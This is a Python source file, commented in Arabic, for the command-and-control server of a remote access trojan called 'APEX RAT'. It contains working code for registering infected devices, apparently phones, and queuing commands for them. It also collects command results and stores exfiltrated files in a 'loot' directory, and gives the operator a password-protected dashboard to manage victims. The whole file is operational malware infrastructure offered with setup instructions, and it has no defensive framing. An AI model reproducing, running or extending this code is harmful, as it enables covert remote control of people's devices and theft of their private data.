"""
APEX RAT — Command & Control server.

التشغيل:
    pip install -r requirements.txt
    python c2.py --host 0.0.0.0 --port 8000 --pass كلمة_السر

لوحة التحكم:  http://SERVER_IP:8000/?p=كلمة_السر
"""
import argparse
import asyncio
import json
import os
import secrets
import sqlite3
import threading
import time
from pathlib import Path
from typing import Optional

import uvicorn
from fastapi import (FastAPI, File, Form, Header, HTTPException, Request,
                     UploadFile, WebSocket, WebSocketDisconnect)
from fastapi.responses import FileResponse, HTMLResponse, JSONResponse

BASE = Path(__file__).resolve().parent
LOOT = BASE / "loot"
LOOT.mkdir(exist_ok=True)
DB_PATH = BASE / "apex.db"
DASH_PASS = os.environ.get("APEX_PASS", "apex")
ONLINE_WINDOW = 45  # ثانية: بعدها يُعتبر الجهاز offline

app = FastAPI(title="APEX RAT", docs_url=None, redoc_url=None)
_lock = threading.Lock()

# ─────────────────────────── قاعدة البيانات ───────────────────────────
def db() -> sqlite3.Connection:
    conn = sqlite3.connect(DB_PATH, timeout=15)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    return conn

def init_db() -> None:
    with db() as conn:
        conn.executescript(
            """
            CREATE TABLE IF NOT EXISTS devices(
                uid TEXT PRIMARY KEY, token TEXT, model TEXT, brand TEXT,
                sdk TEXT, ver TEXT, ip TEXT, first_seen REAL, last_seen REAL);
            CREATE TABLE IF NOT EXISTS commands(
                id INTEGER PRIMARY KEY AUTOINCREMENT, uid TEXT, cmd TEXT,
                args TEXT, status TEXT DEFAULT 'pending', created REAL);
            CREATE TABLE IF NOT EXISTS results(
                id INTEGER PRIMARY KEY AUTOINCREMENT, uid TEXT, cmd_id INTEGER,
                body TEXT, created REAL);
            CREATE TABLE IF NOT EXISTS files(
                id INTEGER PRIMARY KEY AUTOINCREMENT, uid TEXT, name TEXT,
                path TEXT, size INTEGER, created REAL);
            """
        )

def rows(sql: str, params: tuple = ()) -> list:
    with _lock, db() as conn:
        return [dict(r) for r in conn.execute(sql, params).fetchall()]

def one(sql: str, params: tuple = ()) -> Optional[dict]:
    r = rows(sql, params)
    return r[0] if r else None

def run(sql: str, params: tuple = ()) -> int:
    with _lock, db() as conn:
        cur = conn.execute(sql, params)
        return cur.lastrowid or 0

# ─────────────────────────── WebSocket ───────────────────────────
class Hub:
    def __init__(self) -> None:
        self.clients: set[WebSocket] = set()

    async def join(self, ws: WebSocket) -> None:
        await ws.accept()
        self.clients.add(ws)

    def drop(self, ws: WebSocket) -> None:
        self.clients.discard(ws)

    async def push(self, event: str, data: dict) -> None:
        msg = json.dumps({"event": event, "data": data}, ensure_ascii=False)
        for ws in list(self.clients):
            try:
                await ws.send_text(msg)
            except Exception:
                self.drop(ws)

hub = Hub()

# ─────────────────────────── أدوات ───────────────────────────
def guard(key: Optional[str]) -> None:
    if key != DASH_PASS:
        raise HTTPException(401, "كلمة السر غير صحيحة")

def device_or_404(uid: str) -> dict:
    dev = one("SELECT * FROM devices WHERE uid=?", (uid,))
    if not dev:
        raise HTTPException(404, "جهاز غير معروف")
    return dev

def public_device(d: dict) -> dict:
    d = dict(d)
    d["online"] = (time.time() - (d.get("last_seen") or 0)) < ONLINE_WINDOW
    d.pop("token", None)
    return d

# ─────────────────────────── واجهة الوكيل ───────────────────────────
@app.post("/api/register")
async def register(request: Request) -> JSONResponse:
    body = await request.json()
    uid = str(body.get("uid") or "").strip()
    if not uid:
        raise HTTPException(400, "uid مطلوب")
    token = secrets.token_hex(16)
    now = time.time()
    ip = request.client.host if request.client else "?"
    with _lock, db() as conn:
        conn.execute(
            """INSERT INTO devices(uid,token,model,brand,sdk,ver,ip,first_seen,last_seen)
               VALUES(?,?,?,?,?,?,?,?,?)
               ON CONFLICT(uid) DO UPDATE SET token=excluded.token,
                 model=excluded.model, brand=excluded.brand, sdk=excluded.sdk,
                 ver=excluded.ver, ip=excluded.ip, last_seen=excluded.last_seen""",
            (uid, token, body.get("model", "?"), body.get("brand", "?"),
             body.get("sdk", "?"), body.get("ver", "?"), ip, now, now),
        )
    dev = public_device(device_or_404(uid))
    await hub.push("device", dev)
    return JSONResponse({"token": token, "poll": 5})

@app.get("/api/poll")
async def poll(uid: str, token: str) -> JSONResponse:
    dev = device_or_404(uid)
    if dev["token"] != token:
        raise HTTPException(401, "token غير صحيح")
    run("UPDATE devices SET last_seen=? WHERE uid=?", (time.time(), uid))
    cmd = one("SELECT * FROM commands WHERE uid=? AND status='pending' "
              "ORDER BY id LIMIT 1", (uid,))
    if not cmd:
        return JSONResponse({"cmd": None})
    run("UPDATE commands SET status='sent' WHERE id=?", (cmd["id"],))
    return JSONResponse({"cmd": cmd["cmd"], "args": cmd["args"] or "",
                         "id": cmd["id"]})

@app.post("/api/result")
async def result(request: Request) -> JSONResponse:
    body = await request.json()
    uid = str(body.get("uid") or "")
    dev = device_or_404(uid)
    if dev["token"] != body.get("token"):
        raise HTTPException(401, "token غير صحيح")
    cmd_id = body.get("id")
    text = str(body.get("body") or "")[:200_000]
    run("INSERT INTO results(uid,cmd_id,body,created) VALUES(?,?,?,?)",
        (uid, cmd_id, text, time.time()))
    if cmd_id:
        run("UPDATE commands SET status='done' WHERE id=?", (cmd_id,))
    run("UPDATE devices SET last_seen=? WHERE uid=?", (time.time(), uid))
    await hub.push("result", {"uid": uid, "cmd_id": cmd_id, "body": text})
    return JSONResponse({"ok": True})

@app.post("/api/upload")
async def upload(uid: str = Form(...), token: str = Form(...),
                 name: str = Form("file.bin"),
                 file: UploadFile = File(...)) -> JSONResponse:
    dev = device_or_404(uid)
    if dev["token"] != token:
        raise HTTPException(401, "token غير صحيح")
    safe = "".join(c for c in name if c.isalnum() or c in "._-") or "file.bin"
    folder = LOOT / uid
    folder.mkdir(parents=True, exist_ok=True)
    dest = folder / f"{int(time.time())}_{safe}"
    size = 0
    with dest.open("wb") as fh:
        while chunk := await file.read(1 << 16):
            size += len(chunk)
            fh.write(chunk)
    run("INSERT INTO files(uid,name,path,size,created) VALUES(?,?,?,?,?)",
        (uid, safe, str(dest), size, time.time()))
    await hub.push("file", {"uid": uid, "name": safe, "size": size})
    return JSONResponse({"ok": True, "saved": safe})

# ─────────────────────────── واجهة اللوحة ───────────────────────────
@app.get("/", response_class=HTMLResponse)
async def index() -> HTMLResponse:
    return HTMLResponse((BASE / "dashboard.html").read_text(encoding="utf-8"))

@app.get("/api/devices")
async def devices(x_apex_key: Optional[str] = Header(None)) -> JSONResponse:
    guard(x_apex_key)
    data = [public_device(d) for d in rows("SELECT * FROM devices ORDER BY last_seen DESC")]
    return JSONResponse(data)

@app.get("/api/history")
async def history(uid: str, x_apex_key: Optional[str] = Header(None)) -> JSONResponse:
    guard(x_apex_key)
    return JSONResponse({
        "results": rows("SELECT * FROM results WHERE uid=? ORDER BY id DESC LIMIT 200", (uid,)),
        "files": rows("SELECT * FROM files WHERE uid=? ORDER BY id DESC LIMIT 200", (uid,)),
    })

@app.post("/api/cmd")
async def send_cmd(request: Request, x_apex_key: Optional[str] = Header(None)) -> JSONResponse:
    guard(x_apex_key)
    body = await request.json()
    uid = str(body.get("uid") or "")
    cmd = str(body.get("cmd") or "").strip()
    if not cmd:
        raise HTTPException(400, "الأمر فارغ")
    device_or_404(uid)
    cid = run("INSERT INTO commands(uid,cmd,args,created) VALUES(?,?,?,?)",
              (uid, cmd, str(body.get("args") or ""), time.time()))
    await hub.push("cmd", {"uid": uid, "cmd": cmd, "id": cid})
    return JSONResponse({"ok": True, "id": cid})

@app.get("/api/file/{fid}")
async def get_file(fid: int, x_apex_key: Optional[str] = Header(None)):
    guard(x_apex_key)
    rec = one("SELECT * FROM files WHERE id=?", (fid,))
    if not rec or not Path(rec["path"]).exists():
        raise HTTPException(404, "الملف غير موجود")
    return FileResponse(rec["path"], filename=rec["name"])

@app.websocket("/ws")
async def ws_endpoint(ws: WebSocket, p: str = "") -> None:
    if p != DASH_PASS:
        await ws.close(code=4401)
        return
    await hub.join(ws)
    try:
        while True:
            await ws.receive_text()
    except WebSocketDisconnect:
        hub.drop(ws)

def main() -> None:
    global DASH_PASS
    ap = argparse.ArgumentParser(description="APEX RAT C2")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--pass", dest="password", default=DASH_PASS)
    args = ap.parse_args()
    DASH_PASS = args.password
    init_db()
    print(f"[+] لوحة التحكم: http://{args.host}:{args.port}/?p={DASH_PASS}")
    uvicorn.run(app, host=args.host, port=args.port, log_level="warning")

if __name__ == "__main__":
    main()